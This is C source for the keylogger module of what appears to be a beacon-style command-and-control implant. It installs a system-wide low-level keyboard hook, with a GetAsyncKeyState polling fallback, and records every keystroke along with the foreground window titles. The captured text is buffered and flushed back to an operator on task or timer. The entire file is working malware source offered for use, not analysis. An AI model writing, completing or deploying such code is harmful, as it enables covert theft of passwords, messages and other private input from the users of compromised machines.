/*
 * keylog.c - keystroke capture (wire task type 20 "keylog"; see keylog.h
 * and docs/protocol.md "Keylogger").
 *
 * Two capture modes, one session:
 *
 *   hook (preferred) - a WH_KEYBOARD_LL global hook installed on a
 *     dedicated thread that pumps its own message queue (PeekMessage:
 *     retrieving the queued hook messages is what invokes the proc).
 *     Every keystroke system-wide is seen, including during the beacon's
 *     sleep.
 *   poll (fallback) - when the hook cannot be installed, a dedicated
 *     thread edge-detects GetAsyncKeyState over all 256 virtual key
 *     codes every ~50 ms. Very fast taps can be missed; the start
 *     result says which mode won.
 *
 * Both modes funnel into kl_record_key(), which encodes the keystroke
 * (printable char, or a named token like {CTRL}/{ENTER}; held CTRL/ALT/
 * WIN prefix combos like "{CTRL}+c") plus a "[window: <title>]" context
 * line when the foreground window changed, and appends it to a retained
 * growable buffer capped at the session's max (ring: oldest bytes drop
 * with a "...[dropped N bytes]" marker in the next report).
 *
 * Thread safety: one capture thread at a time; the buffer and session
 * state are guarded by a tiny spinlock (Interlocked* compiler intrinsics
 * - lock cmpxchg/xchg on x64/i386, no api-table entry needed, PIC-safe).
 * The beacon thread reads via keylog_stop/flush/pump; the capture thread
 * writes via kl_record_key.
 */

#include "keylog.h"

#include "pic_api.h"
#include "pic_alloc.h"
#include "pic_fmt.h"

#include <stdarg.h>
#include <string.h>

/* ------------------------------------------------------------------ */
/* state                                                              */
/* ------------------------------------------------------------------ */

typedef struct {
    /* spinlock; first field, never reset while held */
    volatile LONG lock;

    int      active;
    keylog_mode mode;
    uint32_t interval;  /* auto-flush seconds, 0 = manual only */
    uint32_t max_bytes; /* buffer cap */
    uint64_t task_id;   /* start task (auto-flush results ride it) */

    char    *buf;       /* retained keystroke text, NUL-terminated */
    size_t   len;
    size_t   cap;
    size_t   delta_from;           /* bytes before this were reported */
    size_t   dropped_pending;      /* drops not yet announced */

    HANDLE   thread;       /* capture thread (hook or poll) */
    volatile LONG quit;     /* stop requested (capture thread reads) */
    volatile LONG hook_ready; /* hook thread: 1 installed, -1 failed */
    ULONGLONG last_flush_tick; /* kl_now_ms() at the last report */

    /* capture-thread-only: */
    HWND last_fg; /* foreground window at the last context line */
} keylog_ctx;

static keylog_ctx g_kl;

static void kl_lock(void)
{
    while (InterlockedCompareExchange(&g_kl.lock, 1, 0) != 0) {
        api.Sleep(0);
    }
}

static void kl_unlock(void)
{
    InterlockedExchange(&g_kl.lock, 0);
}

static ULONGLONG kl_now_ms(void)
{
    return api.GetTickCount64 ? api.GetTickCount64() : 0;
}

/* ------------------------------------------------------------------ */
/* buffer                                                             */
/* ------------------------------------------------------------------ */

/* Drops *drop* bytes from the front of the buffer (ring semantics): the
 * delta mark shifts with them and the count feeds the next report's
 * "...[dropped N bytes]" marker. Caller holds the lock. */
static void kl_drop_front_locked(size_t drop)
{
    if (!drop || !g_kl.len) {
        return;
    }
    if (drop > g_kl.len) {
        drop = g_kl.len;
    }
    if (drop >= g_kl.delta_from) {
        g_kl.delta_from = 0;
    } else {
        g_kl.delta_from -= drop;
    }
    memmove(g_kl.buf, g_kl.buf + drop, g_kl.len - drop);
    g_kl.len -= drop;
    g_kl.buf[g_kl.len] = '\0';
    g_kl.dropped_pending += drop;
}

/* Appends *data* to the retained buffer, keeping it at or below the cap
 * (oldest bytes drop when over). Caller holds the lock. 0 on success,
 * -1 on OOM (the buffer keeps whatever it had). */
static int kl_append_locked(const char *data, size_t len)
{
    if (!len) {
        return 0;
    }
    if (g_kl.len + len > g_kl.max_bytes) {
        /* make room in chunks: half the cap (at least one byte) */
        size_t drop = g_kl.max_bytes / 2;
        if (drop == 0) {
            drop = 1;
        }
        kl_drop_front_locked(drop);
    }
    size_t want = g_kl.len + len + 1; /* + the NUL terminator */
    if (want > g_kl.cap) {
        size_t ncap = g_kl.cap ? g_kl.cap : 4096;
        while (ncap < want) {
            ncap *= 2;
        }
        char *nb = (char *)xrealloc(g_kl.buf, ncap);
        if (!nb) {
            return -1;
        }
        g_kl.buf = nb;
        g_kl.cap = ncap;
    }
    memcpy(g_kl.buf + g_kl.len, data, len);
    g_kl.len += len;
    g_kl.buf[g_kl.len] = '\0';
    /* pathological: a single record larger than the whole cap keeps only
     * its newest max_bytes */
    if (g_kl.len > g_kl.max_bytes) {
        kl_drop_front_locked(g_kl.len - g_kl.max_bytes);
    }
    return 0;
}

/* Emits the pending drop marker (if any) + *data* into *out. Caller
 * holds the lock. Nonzero on an sb_append OOM (partial output). */
static int kl_emit_locked(strbuf *out, const char *data, size_t len)
{
    int oom = 0;
    if (g_kl.dropped_pending) {
        char marker[64];
        int n = pic_snprintf(marker, sizeof(marker),
                             "...[dropped %lu bytes]\n",
                             (unsigned long)g_kl.dropped_pending);
        if (n > 0 && (size_t)n < sizeof(marker)) {
            oom |= sb_append(out, marker, (size_t)n);
        }
        g_kl.dropped_pending = 0;
    }
    if (len) {
        oom |= sb_append(out, data, len);
    }
    return oom;
}

/* ------------------------------------------------------------------ */
/* keystroke encoding                                                 */
/* ------------------------------------------------------------------ */

/* US-layout mapping for the punctuation row and numpad operators.
 * Non-US layouts may mis-map these; letters/digits are layout-
 * independent. */
typedef struct {
    int    vk;
    char   unshifted;
    char   shifted;
} kl_oem_map;

static const kl_oem_map k_oem_map[] = {
    { 0xBA, ';', ':'  }, /* VK_OEM_1    ;: */
    { 0xBB, '=', '+'  }, /* VK_OEM_PLUS  =+ */
    { 0xBC, ',', '<'  }, /* VK_OEM_COMMA ,< */
    { 0xBD, '-', '_'  }, /* VK_OEM_MINUS -_ */
    { 0xBE, '.', '>'  }, /* VK_OEM_PERIOD .> */
    { 0xBF, '/', '?'  }, /* VK_OEM_2    /? */
    { 0xC0, '`', '~'  }, /* VK_OEM_3    `~ */
    { 0xDB, '[', '{'  }, /* VK_OEM_4    [{ */
    { 0xDC, '\\', '|' }, /* VK_OEM_5    \| */
    { 0xDD, ']', '}'  }, /* VK_OEM_6    ]} */
    { 0xDE, '\'', '"' }, /* VK_OEM_7    '" */
    { VK_MULTIPLY, '*', 0 },
    { VK_ADD, '+', 0 },
    { VK_SUBTRACT, '-', 0 },
    { VK_DECIMAL, '.', 0 },
    { VK_DIVIDE, '/', 0 },
};

/* Named tokens for the special keys (docs/protocol.md "Keylogger"). */
static const struct {
    int         vk;
    const char *token;
} k_named[] = {
    { VK_BACK, "{BACKSPACE}" },
    { VK_RETURN, "{ENTER}" },
    { VK_TAB, "{TAB}" },
    { VK_ESCAPE, "{ESC}" },
    { VK_DELETE, "{DEL}" },
    { VK_INSERT, "{INS}" },
    { VK_PRIOR, "{PGUP}" },
    { VK_NEXT, "{PGDN}" },
    { VK_HOME, "{HOME}" },
    { VK_END, "{END}" },
    { VK_LEFT, "{LEFT}" },
    { VK_UP, "{UP}" },
    { VK_RIGHT, "{RIGHT}" },
    { VK_DOWN, "{DOWN}" },
    { VK_CAPITAL, "{CAPSLOCK}" },
    { VK_SNAPSHOT, "{PRTSC}" },
    { VK_SCROLL, "{SCROLLLOCK}" },
    { VK_PAUSE, "{PAUSE}" },
    { VK_NUMLOCK, "{NUMLOCK}" },
};

static int kl_key_down(int vk)
{
    return api.GetAsyncKeyState && (api.GetAsyncKeyState(vk) & 0x8000) != 0;
}

static int kl_caps_on(void)
{
    return api.GetKeyState && (api.GetKeyState(VK_CAPITAL) & 1) != 0;
}

/*
 * Encodes one virtual key as text (no trailing newline) into *out.
 * Returns the length written, or 0 for keys with nothing to log (bare
 * modifier presses - their state rides the combos of the keys pressed
 * while held - and unmapped codes).
 *
 * Letters and digit-row symbols carry their shifted form directly (no
 * {SHIFT} prefix); any other key pressed with SHIFT gets a {SHIFT}
 * prefix. Held CTRL/ALT/WIN prefix combos: "{CTRL}+c".
 */
static int kl_key_text(char *out, size_t cap, int vk)
{
    if (!out || cap == 0) {
        return 0;
    }
    out[0] = '\0';

    /* bare modifiers: nothing on their own */
    switch (vk) {
    case VK_SHIFT: case VK_LSHIFT: case VK_RSHIFT:
    case VK_CONTROL: case VK_LCONTROL: case VK_RCONTROL:
    case VK_MENU: case VK_LMENU: case VK_RMENU:
    case VK_LWIN: case VK_RWIN:
        return 0;
    }

    const int shift = kl_key_down(VK_SHIFT);
    const int ctrl  = kl_key_down(VK_CONTROL);
    const int alt   = kl_key_down(VK_MENU);
    const int win   = kl_key_down(VK_LWIN) || kl_key_down(VK_RWIN);

    /* the keystroke itself + whether SHIFT is already baked into it */
    char key[32];
    int  key_len = 0;
    int  shift_baked = 0;

    if (vk >= 'A' && vk <= 'Z') {
        char c = (char)('a' + (vk - 'A'));
        if (shift ^ kl_caps_on()) {
            c = (char)(c - 'a' + 'A');
        }
        key[0] = c;
        key_len = 1;
        shift_baked = 1;
    } else if (vk >= '0' && vk <= '9') {
        static const char shifted[] = "!@#$%^&*()";
        key[0] = shift ? shifted[vk - '0'] : (char)vk;
        key_len = 1;
        shift_baked = 1;
    } else if (vk >= VK_NUMPAD0 && vk <= VK_NUMPAD9) {
        key[0] = (char)('0' + (vk - VK_NUMPAD0));
        key_len = 1;
        shift_baked = 1;
    } else if (vk == VK_SPACE) {
        key[0] = ' ';
        key_len = 1;
        shift_baked = 1;
    } else {
        int mapped = 0;
        for (size_t i = 0; i < sizeof(k_oem_map) / sizeof(k_oem_map[0]);
             i++) {
            if (k_oem_map[i].vk != vk) {
                continue;
            }
            char c = shift ? k_oem_map[i].shifted : k_oem_map[i].unshifted;
            if (c) {
                key[0] = c;
                key_len = 1;
                mapped = 1;
            }
            break;
        }
        if (!mapped) {
            for (size_t i = 0; i < sizeof(k_named) / sizeof(k_named[0]);
                 i++) {
                if (k_named[i].vk == vk) {
                    key_len = (int)strlen(k_named[i].token);
                    if ((size_t)key_len > sizeof(key) - 1) {
                        key_len = (int)sizeof(key) - 1;
                    }
                    memcpy(key, k_named[i].token, (size_t)key_len);
                    mapped = 1;
                    break;
                }
            }
        }
        if (!mapped && vk >= 0x70 && vk <= 0x87) {
            /* F1-F24 (VK_F1..VK_F24 are contiguous) */
            key_len = pic_snprintf(key, sizeof(key), "{F%d}", vk - 0x70 + 1);
            if (key_len < 0) {
                return 0;
            }
            mapped = 1;
        }
        if (!mapped) {
            return 0; /* unmapped: nothing to log */
        }
    }

    /* combo prefix: held modifiers (+ {SHIFT} when not baked into the
     * character itself) */
    char combo[80];
    size_t cn = 0;
    if (ctrl) {
        cn += (size_t)pic_snprintf(combo + cn, sizeof(combo) - cn, "{CTRL}+");
    }
    if (alt) {
        cn += (size_t)pic_snprintf(combo + cn, sizeof(combo) - cn, "{ALT}+");
    }
    if (shift && !shift_baked) {
        cn += (size_t)pic_snprintf(combo + cn, sizeof(combo) - cn, "{SHIFT}+");
    }
    if (win) {
        cn += (size_t)pic_snprintf(combo + cn, sizeof(combo) - cn, "{WIN}+");
    }
    if (cn > sizeof(combo) - 1) {
        cn = sizeof(combo) - 1;
    }

    int n = pic_snprintf(out, cap, "%.*s%.*s", (int)cn, combo, key_len, key);
    if (n < 0) {
        return 0;
    }
    return n;
}

/* Wide -> UTF-8 (xmalloc'd, NULL on failure). */
static char *kl_w2a(const wchar_t *wide)
{
    if (!api.WideCharToMultiByte) {
        return NULL;
    }
    int n = api.WideCharToMultiByte(CP_UTF8, 0, wide, -1, NULL, 0, NULL, NULL);
    if (n <= 0) {
        return NULL;
    }
    char *out = (char *)xmalloc((size_t)n);
    if (!out) {
        return NULL;
    }
    if (api.WideCharToMultiByte(CP_UTF8, 0, wide, -1, out, n, NULL, NULL) ==
        0) {
        xfree(out);
        return NULL;
    }
    return out;
}

/* One keystroke -> one line (plus a "[window: <title>]" context line
 * when the foreground window changed since the last logged key). Runs
 * on the capture thread. Unmapped keys produce nothing at all - not
 * even the context line - so the window context stays attached to the
 * next keystroke that IS logged. */
static void kl_record_key(int vk)
{
    char key[96];
    int kn = kl_key_text(key, sizeof(key), vk);
    if (kn <= 0) {
        return;
    }

    char line[768];
    size_t n = 0;
#define KL_FMT(offset_fmt, ...)                                             \
    do {                                                                   \
        int w_ = pic_snprintf(line + n, sizeof(line) - n, offset_fmt,       \
                              __VA_ARGS__);                                 \
        if (w_ > 0) {                                                       \
            n += (size_t)w_;                                                \
            if (n > sizeof(line) - 1) {                                     \
                n = sizeof(line) - 1;                                       \
            }                                                              \
        }                                                                  \
    } while (0)

    if (api.GetForegroundWindow && api.GetWindowTextW) {
        HWND fg = api.GetForegroundWindow();
        if (fg != g_kl.last_fg) {
            g_kl.last_fg = fg;
            wchar_t title[256];
            if (api.GetWindowTextW(fg, title,
                                   (int)(sizeof(title) / sizeof(title[0])) -
                                       1) > 0) {
                char *u = kl_w2a(title);
                if (u) {
                    /* Budget the title against the KEY line that must
                     * still fit: a near-cap multibyte title used to
                     * eat the whole line and drop the keystroke with
                     * it. Cut at a UTF-8 boundary, not mid-character. */
                    size_t room = sizeof(line) - n;
                    size_t key_reserve = sizeof(key) + 4;
                    size_t budget =
                        room > key_reserve + 12 ? room - key_reserve - 12 : 0;
                    if (budget) {
                        size_t ul = strlen(u);
                        if (ul > budget) {
                            while (budget && ((unsigned char)u[budget] & 0xC0) == 0x80) {
                                budget--;
                            }
                        }
                        KL_FMT("[window: %.*s]\n", (int)budget, u);
                    }
                    xfree(u);
                }
            }
        }
    }
    KL_FMT("%s\n", key);
#undef KL_FMT

    kl_lock();
    if (g_kl.active) {
        kl_append_locked(line, n);
    }
    kl_unlock();
}

/* ------------------------------------------------------------------ */
/* capture threads                                                    */
/* ------------------------------------------------------------------ */

/* WH_KEYBOARD_LL proc: keydowns only (keyup would double every record);
 * the injected-flag is kept (it is a real keystroke as far as the
 * buffer is concerned). Always chains. */
static LRESULT CALLBACK kl_hook_proc(int code, WPARAM wp, LPARAM lp)
{
    if (code >= 0 && (wp == WM_KEYDOWN || wp == WM_SYSKEYDOWN)) {
        KBDLLHOOKSTRUCT *k = (KBDLLHOOKSTRUCT *)lp;
        if (k) {
            kl_record_key((int)k->vkCode);
        }
    }
    return api.CallNextHookEx(NULL, code, wp, lp);
}

static DWORD WINAPI kl_hook_thread(LPVOID arg)
{
    (void)arg;
    /* WH_KEYBOARD_LL: the hook proc runs on the INSTALLING thread while
     * it pumps messages. PeekMessage(PM_REMOVE) retrieves the queued
     * hook messages (which is what invokes the proc); the messages
     * themselves are discarded.
     *
     * The thread OWNS its hook handle locally: writing the session
     * global outside the lock let a lagging thread from a previous
     * session unhook (and clear) a NEW session's hook. The global is
     * bookkeeping only (published under the lock by keylog_start). */
    HHOOK hook = api.SetWindowsHookExW(WH_KEYBOARD_LL, kl_hook_proc,
                                       api.GetModuleHandleA(NULL), 0);
    InterlockedExchange(&g_kl.hook_ready, hook ? 1 : -1);
    if (!hook) {
        return 0;
    }
    MSG m;
    while (!g_kl.quit) {
        while (api.PeekMessageW(&m, NULL, 0, 0, PM_REMOVE)) {
            /* retrieved; the hook proc already ran */
        }
        api.Sleep(10);
    }
    api.UnhookWindowsHookEx(hook); /* its own handle, always */
    return 0;
}

static DWORD WINAPI kl_poll_thread(LPVOID arg)
{
    (void)arg;
    /* Edge-detect every virtual key code against the previous tick's
     * state. A key that went down AND up between two ticks is caught by
     * the toggle bit (0x0001): both snapshots say "up" but something
     * changed. ~50 ms granularity: very fast taps can still be missed -
     * the fallback's known limitation. */
    SHORT prev[256] = {0};
    while (!g_kl.quit) {
        for (int vk = 0; vk < 256; vk++) {
            SHORT s = api.GetAsyncKeyState(vk);
            int down = (s & 0x8000) != 0;
            int was  = (prev[vk] & 0x8000) != 0;
            if ((down && !was) || (!down && !was && (s & 0x0001))) {
                kl_record_key(vk);
            }
            prev[vk] = s;
        }
        api.Sleep(KEYLOG_POLL_MS);
    }
    return 0;
}

/* ------------------------------------------------------------------ */
/* public API                                                         */
/* ------------------------------------------------------------------ */

static int kl_hook_available(void)
{
    return api.SetWindowsHookExW && api.CallNextHookEx &&
           api.UnhookWindowsHookEx && api.PeekMessageW &&
           api.GetModuleHandleA && api.CreateThread;
}

int keylog_start(uint64_t task_id, uint32_t interval, uint32_t max_bytes,
                 keylog_mode *mode_out)
{
    kl_lock();
    if (g_kl.active) {
        keylog_mode current = g_kl.mode;
        kl_unlock();
        if (mode_out) {
            *mode_out = current;
        }
        return 1; /* already active */
    }

    /* fresh session state */
    xfree(g_kl.buf);
    g_kl.buf = NULL;
    g_kl.len = g_kl.cap = 0;
    g_kl.delta_from = g_kl.dropped_pending = 0;
    g_kl.interval = interval;
    g_kl.max_bytes = max_bytes ? max_bytes : KEYLOG_DEFAULT_MAX;
    g_kl.task_id = task_id;
    g_kl.last_fg = NULL;
    g_kl.quit = 0;
    g_kl.hook_ready = 0;
    g_kl.thread = NULL;
    g_kl.last_flush_tick = kl_now_ms();
    /* The session is live from here: start/stop/flush/pump all run on
     * the beacon thread, so nothing races the provisional state, and
     * the capture thread's first keystrokes append immediately instead
     * of blocking behind setup. */
    g_kl.active = 1;
    g_kl.mode = KEYLOG_MODE_POLL;
    kl_unlock();

    /* hook first, polling fallback (the result reports which won).
     * Thread setup + the install wait run OUTSIDE the spinlock: the
     * hook thread takes kl_lock for every keystroke, and holding the
     * lock across the (up-to-one-second) install wait stalled it. */
    keylog_mode mode = KEYLOG_MODE_POLL;
    HANDLE thread = NULL;
    if (kl_hook_available()) {
        thread = api.CreateThread(NULL, 0, kl_hook_thread, NULL, 0, NULL);
        if (thread) {
            /* wait (briefly) for the install to settle: 1 installed,
             * -1 failed; SetWindowsHookExW is synchronous, so this is
             * milliseconds in practice */
            for (int i = 0; i < 100 &&
                 InterlockedCompareExchange(&g_kl.hook_ready, 0, 0) == 0;
                 i++) {
                api.Sleep(10);
            }
            if (InterlockedCompareExchange(&g_kl.hook_ready, 0, 0) == 1) {
                mode = KEYLOG_MODE_HOOK;
            } else {
                /* install failed (or the thread is wedged): join it and
                 * fall back to polling */
                api.WaitForSingleObject(thread, 2000);
                api.CloseHandle(thread);
                thread = NULL;
            }
        }
    }
    if (mode == KEYLOG_MODE_POLL && !thread) {
        /* The poll loop calls GetAsyncKeyState every tick: require the
         * slot (a host without user32 would NULL-deref the thread). */
        if (api.CreateThread && api.GetAsyncKeyState) {
            thread = api.CreateThread(NULL, 0, kl_poll_thread, NULL, 0, NULL);
        }
    }
    if (!thread) {
        kl_lock();
        g_kl.active = 0;
        g_kl.mode = KEYLOG_MODE_POLL;
        kl_unlock();
        if (mode_out) {
            *mode_out = KEYLOG_MODE_POLL;
        }
        return -1;
    }

    kl_lock();
    g_kl.thread = thread;
    g_kl.mode = mode;
    kl_unlock();
    if (mode_out) {
        *mode_out = mode;
    }
    return 0;
}

int keylog_stop(strbuf *out)
{
    kl_lock();
    if (!g_kl.active) {
        kl_unlock();
        return -1;
    }
    HANDLE thread = g_kl.thread;
    InterlockedExchange(&g_kl.quit, 1);
    kl_unlock();

    /* join the capture thread (the hook loop exits within ~10 ms, the
     * poll loop within one tick); the hook thread unhooks ITS OWN
     * handle on the way out, so a lagging thread from a previous
     * session can never strand a new one's hook */
    if (thread) {
        api.WaitForSingleObject(thread, 2000);
        api.CloseHandle(thread);
    }

    kl_lock();
    /* FULL buffer (not just the delta): stop reports everything captured
     * since start - the documented, CS-like semantics */
    kl_emit_locked(out, g_kl.buf, g_kl.len);
    xfree(g_kl.buf);
    g_kl.buf = NULL;
    g_kl.len = g_kl.cap = 0;
    g_kl.delta_from = g_kl.dropped_pending = 0;
    g_kl.thread = NULL;
    g_kl.active = 0;
    g_kl.interval = g_kl.max_bytes = 0;
    g_kl.task_id = 0;
    kl_unlock();
    return 0;
}

int keylog_flush(strbuf *out)
{
    kl_lock();
    if (!g_kl.active) {
        kl_unlock();
        return -1;
    }
    kl_emit_locked(out, g_kl.buf + g_kl.delta_from,
                   g_kl.len - g_kl.delta_from);
    g_kl.delta_from = g_kl.len;
    g_kl.last_flush_tick = kl_now_ms();
    kl_unlock();
    return 0;
}

int keylog_state_get(keylog_state *st)
{
    if (!st) {
        return 0;
    }
    kl_lock();
    st->active = g_kl.active;
    st->mode = g_kl.mode;
    st->interval = g_kl.interval;
    st->max_bytes = g_kl.max_bytes;
    st->task_id = g_kl.task_id;
    int active = g_kl.active;
    kl_unlock();
    return active;
}

int keylog_pump(strbuf *out)
{
    if (!api.GetTickCount64) {
        return 0;
    }
    kl_lock();
    if (!g_kl.active || !g_kl.interval) {
        kl_unlock();
        return 0;
    }
    ULONGLONG now = kl_now_ms();
    if (now - g_kl.last_flush_tick < (ULONGLONG)g_kl.interval * 1000ULL) {
        kl_unlock();
        return 0;
    }
    size_t avail = g_kl.len - g_kl.delta_from;
    if (!avail && !g_kl.dropped_pending) {
        kl_unlock();
        return 0; /* nothing new since the last flush */
    }
    kl_emit_locked(out, g_kl.buf + g_kl.delta_from, avail);
    g_kl.delta_from = g_kl.len;
    g_kl.last_flush_tick = now;
    kl_unlock();
    return 1;
}